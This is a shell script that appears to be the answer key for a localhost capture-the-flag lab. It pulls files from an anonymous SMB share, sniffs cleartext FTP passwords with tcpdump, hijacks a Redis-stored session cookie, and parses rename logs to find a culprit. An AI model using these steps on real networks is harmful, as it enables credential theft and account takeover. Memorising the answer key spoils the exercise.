echo "line=b"
paper=$(smbclient -N //localhost/office -c ls 2>/dev/null | awk '{print $1}' | grep salaries)
echo "share=$(smbclient -N //localhost/office -c "get $paper -" 2>/dev/null | grep -o 'FLAG{.*}')"
timeout 25 tcpdump -n -l -i eth0 -A port 21 2>/dev/null | grep -am1 PASS | sed 's/.*PASS //' | tr -d '\r' | sed 's/^/plain=/'
card=$(redis-cli keys 'session:*' | while read k; do [ "$(redis-cli get "$k")" = ada ] && echo "${k#session:}"; done)
echo "session=$(curl -s -b "session=$card" http://localhost/ | grep -o 'FLAG{[^}]*}')"
minute=$(grep renameat /var/log/lantern/shares.log | cut -d: -f1,2 | sort | uniq -c | sort -n | tail -1 | awk '{print $2}')
echo "alarm=$(grep renameat /var/log/lantern/shares.log | grep "^$minute" | cut -d'|' -f3 | sort | uniq -c | sort -n | tail -1 | awk '{print $2}')"
